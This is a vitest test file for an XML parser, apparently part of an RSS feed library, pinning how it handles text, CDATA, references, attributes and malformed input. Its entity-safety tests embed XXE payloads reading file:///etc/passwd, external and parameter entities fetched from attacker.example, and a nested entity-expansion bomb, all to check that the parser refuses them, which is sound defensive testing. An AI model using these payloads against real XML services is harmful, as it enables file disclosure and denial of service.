/**
 * Tests for parsing XML documents into plain document data, pinning the subset a
 * feed can rely on: text, CDATA, references, prefixed names, skipped constructs,
 * and the malformed inputs a caller receives back as an error.
 *
 * @author [Sergio Xalambrí](https://sergiodxa.com)
 * @copyright Sergio Xalambrí 2026
 */

import { isFailure, isSuccess } from "@sdxc/result";
import { describe, expect, test } from "vitest";

import { parseDocument } from "./parse-document.js";

/**
 * Parses a source that the test expects to succeed and returns its root element.
 */
function parseRoot(source: string) {
	let result = parseDocument(source);
	if (isFailure(result)) throw result.error;
	return result.data.root;
}

/**
 * Parses a source under preserved whitespace and returns its root element.
 */
function preserveRoot(source: string) {
	let result = parseDocument(source, "preserve");
	if (isFailure(result)) throw result.error;
	return result.data.root;
}

/**
 * Parses a source that the test expects to fail and returns the error message.
 */
function parseError(source: string) {
	let result = parseDocument(source);
	if (isSuccess(result))
		throw new Error(`Expected a failure, parsed ${JSON.stringify(result.data)}`);
	return result.error.message;
}

describe("parseDocument", () => {
	test("parses RSS-like XML into plain document data", () => {
		let result = parseDocument(`<?xml version="1.0" encoding="UTF-8"?>
<rss version="2.0" xmlns:content="http://purl.org/rss/1.0/modules/content/">
	<channel>
		<title>Feed</title>
		<item>
			<description><![CDATA[Hello <strong>world</strong>]]></description>
			<content:encoded><![CDATA[<p>Markup</p>]]></content:encoded>
		</item>
	</channel>
</rss>`);

		expect(isSuccess(result)).toBe(true);
		if (isSuccess(result)) {
			expect(result.data).toEqual({
				declaration: { version: "1.0", encoding: "UTF-8" },
				root: {
					name: "rss",
					attributes: {
						version: "2.0",
						"xmlns:content": "http://purl.org/rss/1.0/modules/content/",
					},
					children: [
						{
							name: "channel",
							attributes: {},
							children: [
								{ name: "title", attributes: {}, children: ["Feed"] },
								{
									name: "item",
									attributes: {},
									children: [
										{
											name: "description",
											attributes: {},
											children: ["Hello <strong>world</strong>"],
										},
										{
											name: "content:encoded",
											attributes: {},
											children: ["<p>Markup</p>"],
										},
									],
								},
							],
						},
					],
				},
			});
		}
	});

	test("reads every declaration attribute", () => {
		let result = parseDocument(`<?xml version="1.1" encoding="utf-8" standalone="yes"?><r/>`);

		expect(isSuccess(result)).toBe(true);
		if (isSuccess(result)) {
			expect(result.data.declaration).toEqual({
				version: "1.1",
				encoding: "utf-8",
				standalone: "yes",
			});
		}
	});

	test("omits the declaration when the document has none", () => {
		let result = parseDocument("<r/>");

		expect(isSuccess(result)).toBe(true);
		if (isSuccess(result)) expect(result.data.declaration).toBeUndefined();
	});

	test("reads a declaration padded with a long whitespace run in linear time", () => {
		let started = performance.now();
		let unterminated = parseDocument(`<?xml\t${"\t".repeat(50_000)}`);
		let padded = parseDocument(`<?xml\t${"\t".repeat(50_000)}version="1.0"?><r/>`);

		expect(performance.now() - started).toBeLessThan(500);
		expect(isFailure(unterminated)).toBe(true);
		expect(isSuccess(padded) && padded.data.declaration).toEqual({ version: "1.0" });
	});

	test("skips long runs of malformed declaration attributes in linear time", () => {
		let started = performance.now();
		let names = parseDocument(`<?xml version="1.0" ${":".repeat(50_000)}?><r/>`);
		let pairs = parseDocument(`<?xml encoding="utf-8" ${':="a'.repeat(50_000)}?><r/>`);

		expect(performance.now() - started).toBeLessThan(500);
		expect(isSuccess(names) && names.data.declaration).toEqual({ version: "1.0" });
		expect(isSuccess(pairs) && pairs.data.declaration).toEqual({ encoding: "utf-8" });
	});

	test("skips a declaration value broken across lines", () => {
		let result = parseDocument(`<?xml version="1.0" encoding="utf\n-8"?><r/>`);

		expect(isSuccess(result) && result.data.declaration).toEqual({ version: "1.0" });
	});
});

describe("parseDocument text", () => {
	test("drops text that is only indentation", () => {
		expect(parseRoot("<r>\n\t<t>x</t>\n</r>")).toEqual({
			name: "r",
			attributes: {},
			children: [{ name: "t", attributes: {}, children: ["x"] }],
		});
	});

	test("keeps space that surrounds real content", () => {
		expect(parseRoot("<r><t> spaced </t></r>").children).toEqual([
			{ name: "t", attributes: {}, children: [" spaced "] },
		]);
	});

	test("drops a reference that decodes to whitespace alone", () => {
		expect(parseRoot("<r><t>&#32;</t></r>").children).toEqual([
			{ name: "t", attributes: {}, children: [] },
		]);
	});

	test("keeps text and elements interleaved in source order", () => {
		expect(parseRoot("<r><t>before<b>bold</b>after</t></r>").children).toEqual([
			{
				name: "t",
				attributes: {},
				children: ["before", { name: "b", attributes: {}, children: ["bold"] }, "after"],
			},
		]);
	});

	test("keeps a raw CDATA terminator in text", () => {
		expect(parseRoot("<r><t>a]]>b</t></r>").children).toEqual([
			{ name: "t", attributes: {}, children: ["a]]>b"] },
		]);
	});
});

describe("parseDocument CDATA", () => {
	test("takes CDATA content verbatim", () => {
		expect(parseRoot("<r><t><![CDATA[a ]] b]]></t></r>").children).toEqual([
			{ name: "t", attributes: {}, children: ["a ]] b"] },
		]);
	});

	test("keeps CDATA as its own node beside adjacent text", () => {
		expect(parseRoot("<r><t>before<![CDATA[mid]]>after</t></r>").children).toEqual([
			{ name: "t", attributes: {}, children: ["before", "mid", "after"] },
		]);
	});

	test("drops CDATA holding only whitespace", () => {
		expect(parseRoot("<r><t>a<![CDATA[   ]]>b</t></r>").children).toEqual([
			{ name: "t", attributes: {}, children: ["a", "b"] },
		]);
	});

	test("fails on an unterminated CDATA section", () => {
		expect(parseError("<r><![CDATA[open</r>")).toBe("Unterminated CDATA section");
	});
});

describe("parseDocument references", () => {
	test("resolves references in text and attributes", () => {
		expect(parseRoot(`<r><t a="x &amp; y &#65;">a &lt; b</t></r>`).children).toEqual([
			{ name: "t", attributes: { a: "x & y A" }, children: ["a < b"] },
		]);
	});

	test("keeps an ampersand that starts no reference", () => {
		expect(parseRoot("<r><t>a & b</t></r>").children).toEqual([
			{ name: "t", attributes: {}, children: ["a & b"] },
		]);
	});

	test("decodes a named entity from the XHTML sets", () => {
		expect(parseRoot("<r><t>caf&eacute; &mdash; ferm&eacute;</t></r>").children).toEqual([
			{ name: "t", attributes: {}, children: ["café — fermé"] },
		]);
	});

	test("fails on a name no entity set declares", () => {
		expect(parseError("<r><t>caf&bogus;</t></r>")).toBe("entity not found:&bogus;");
	});
});

describe("parseDocument attributes", () => {
	test("accepts either quote style and spacing around the equals sign", () => {
		expect(parseRoot(`<r a='v' b = "w"/>`).attributes).toEqual({ a: "v", b: "w" });
	});

	test("keeps an empty value and a bare `>` inside a value", () => {
		expect(parseRoot(`<r a="" b="a>b"/>`).attributes).toEqual({ a: "", b: "a>b" });
	});

	test("collapses literal whitespace but keeps it when written as a reference", () => {
		expect(parseRoot(`<r a="one\ntwo" b="one&#10;two"/>`).attributes).toEqual({
			a: "one two",
			b: "one\ntwo",
		});
	});

	test("fails on an unquoted value", () => {
		expect(parseError("<r a=v/>")).toBe(`attribute "a" missed quot(")!`);
	});

	test("fails on a repeated attribute", () => {
		expect(parseError(`<r a="1" a="2"/>`)).toBe("Attribute a redefined");
	});

	test("keeps attributes named like an object's own members", () => {
		let root = parseRoot(`<r constructor="c" toString="t" __proto__="p"/>`);

		expect(Object.entries(root.attributes ?? {})).toEqual([
			["constructor", "c"],
			["toString", "t"],
			["__proto__", "p"],
		]);
		expect(Object.getPrototypeOf(root.attributes)).toBe(Object.prototype);
	});

	test("fails on a repeated attribute named like an object's own member", () => {
		expect(parseError(`<r __proto__="1" __proto__="2"/>`)).toBe("Attribute __proto__ redefined");
	});
});

describe("parseDocument ignorable constructs", () => {
	test("skips comments, processing instructions and the doctype", () => {
		let source = `<!DOCTYPE rss><r><!-- note --><?php echo 1; ?><t>x</t></r>`;

		expect(parseRoot(source)).toEqual({
			name: "r",
			attributes: {},
			children: [{ name: "t", attributes: {}, children: ["x"] }],
		});
	});

	test("skips a doctype whose internal subset contains a closing bracket", () => {
		let source = `<!DOCTYPE r [<!ENTITY x "y">]><r><t>x</t></r>`;

		expect(parseRoot(source).children).toEqual([{ name: "t", attributes: {}, children: ["x"] }]);
	});

	test("fails on an unterminated comment", () => {
		expect(parseError("<r><!-- open</r>")).toBe("Unterminated comment");
	});
});

describe("parseDocument names", () => {
	test("preserves case, prefixes, dots and dashes", () => {
		let root = parseRoot(`<r><lastBuildDate>x</lastBuildDate><a.b-c/><ns:d/></r>`);

		expect(root.children?.map((child) => (typeof child === "string" ? child : child.name))).toEqual(
			["lastBuildDate", "a.b-c", "ns:d"],
		);
	});

	test("accepts a non-ASCII element name", () => {
		expect(parseRoot("<r><café>x</café></r>").children).toEqual([
			{ name: "café", attributes: {}, children: ["x"] },
		]);
	});
});

describe("parseDocument failures", () => {
	test("returns a failure for malformed XML", () => {
		expect(parseError("<rss><channel></rss>")).toContain("Opening and ending tag mismatch");
	});

	test("names both tags when a closing tag does not match", () => {
		expect(parseError("<rss><channel></rss>")).toBe(
			`Opening and ending tag mismatch: "channel" != "rss"`,
		);
	});

	test("fails when a tag is left open", () => {
		expect(parseError("<r><t>x</t>")).toBe("unclosed xml tag(s): r");
	});

	test("fails when the document has no element", () => {
		expect(parseError("   ")).toBe("missing root element");
		expect(parseError("")).toBe("missing root element");
		expect(parseError(`<?xml version="1.0"?>`)).toBe("missing root element");
	});

	test("fails on text before the root element", () => {
		expect(parseError("hello<a/>")).toBe("Unexpected content outside root element: 'hello'");
	});

	test("fails on content after the root element", () => {
		expect(parseError("<r><t>x</t></r>trailing")).toBe("Extra content at the end of the document");
		expect(parseError("<a/><b/>")).toBe("Extra content at the end of the document");
	});

	test("allows whitespace around the root element", () => {
		expect(parseRoot("\n <r><t>x</t></r>\n  ").name).toBe("r");
	});
});

describe("parseDocument, preserving whitespace", () => {
	test("keeps the indentation between elements", () => {
		expect(preserveRoot("<r>\n\t<t>x</t>\n</r>").children).toEqual([
			"\n\t",
			{ name: "t", attributes: {}, children: ["x"] },
			"\n",
		]);
	});

	test("keeps a whitespace-only CDATA section", () => {
		expect(preserveRoot("<r><![CDATA[  ]]></r>").children).toEqual(["  "]);
	});

	test("keeps a run that decodes to whitespace alone", () => {
		expect(preserveRoot("<r>&#32;</r>").children).toEqual([" "]);
	});

	test("still allows whitespace around the root element", () => {
		expect(preserveRoot("\n <r>x</r>\n  ").name).toBe("r");
	});

	test("still refuses content outside the root element", () => {
		let result = parseDocument(" hello <a/>", "preserve");
		if (isSuccess(result)) throw new Error("Expected a failure");
		expect(result.error.message).toBe("Unexpected content outside root element: ' hello '");
	});

	test("leaves the collapsing default untouched", () => {
		expect(parseRoot("<r>\n\t<t>x</t>\n</r>").children).toEqual([
			{ name: "t", attributes: {}, children: ["x"] },
		]);
	});
});

describe("parseDocument entity safety", () => {
	test("never expands an entity a doctype declares", () => {
		expect(parseError(`<!DOCTYPE r [<!ENTITY x "boom">]><r>&x;</r>`)).toBe("entity not found:&x;");
	});

	test("never resolves an external entity", () => {
		let source = `<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>`;

		expect(parseError(source)).toBe("entity not found:&xxe;");
	});

	test("never resolves an external entity named in an attribute", () => {
		let source = `<!DOCTYPE r [<!ENTITY xxe SYSTEM "https://attacker.example/x">]><r a="&xxe;"/>`;

		expect(parseError(source)).toBe("entity not found:&xxe;");
	});

	test("refuses nested entity declarations at their first reference", () => {
		let declarations = Array.from(
			{ length: 10 },
			(_, level) => `<!ENTITY l${level + 1} "${`&l${level};`.repeat(10)}">`,
		).join("");
		let source = `<!DOCTYPE r [<!ENTITY l0 "lol">${declarations}]><r>&l10;</r>`;

		expect(parseError(source)).toBe("entity not found:&l10;");
	});

	test("ignores parameter entities and an external DTD subset", () => {
		let source = `<!DOCTYPE r SYSTEM "https://attacker.example/r.dtd" [<!ENTITY % p SYSTEM "https://attacker.example/p">%p;]><r>x</r>`;

		expect(parseRoot(source)).toEqual({ name: "r", attributes: {}, children: ["x"] });
	});

	test("decodes a reference once, so its result is never read as markup or a reference", () => {
		expect(parseRoot("<r>&amp;lt;b&amp;gt; &#38;amp; &lt;t&gt;</r>").children).toEqual([
			"&lt;b&gt; &amp; <t>",
		]);
		expect(parseRoot(`<r a="&amp;quot;&#60;x/&#62;"/>`).attributes).toEqual({ a: "&quot;<x/>" });
	});

	test("leaves a doctype declaring a predefined name without effect", () => {
		expect(parseRoot(`<!DOCTYPE r [<!ENTITY lt "boom">]><r>&lt;</r>`).children).toEqual(["<"]);
	});
});

describe("parseDocument scanning", () => {
	test("reads any Unicode space between attributes", () => {
		expect(parseRoot(`<r a="1"　/>`).attributes).toEqual({ a: "1" });
	});

	test("reads names past ASCII by the Name production", () => {
		expect(parseRoot("<é><b·/></é>")).toEqual({
			name: "é",
			attributes: {},
			children: [{ name: "b·", attributes: {}, children: [] }],
		});
	});

	test("closes a tag whose name is followed by whitespace", () => {
		expect(parseRoot("<r><a></a\n></r><!-- -->").children).toEqual([
			{ name: "a", attributes: {}, children: [] },
		]);
		expect(parseRoot("<r><a></a ></r>").children).toEqual([
			{ name: "a", attributes: {}, children: [] },
		]);
	});

	test("names both tags when one name extends the other", () => {
		expect(parseError("<r><a></ab></r>")).toBe(`Opening and ending tag mismatch: "a" != "ab"`);
		expect(parseError("<r><ab></a></r>")).toBe(`Opening and ending tag mismatch: "ab" != "a"`);
	});

	test("fails on a closing tag left open", () => {
		expect(parseError("<r><a></a/></r>")).toBe(`Unterminated closing tag "a".`);
		expect(parseError("<r></r")).toBe(`Unterminated closing tag "r".`);
	});

	test("replaces each tab and line break in an attribute value with a space", () => {
		expect(parseRoot(`<r a="x\ty\r\nz"/>`).attributes).toEqual({ a: "x y  z" });
	});

	test("judges whitespace once references are decoded", () => {
		expect(parseRoot("<r> &#32; </r>").children).toEqual([]);
		expect(parseRoot("<r> &#65; </r>").children).toEqual([" A "]);
	});
});
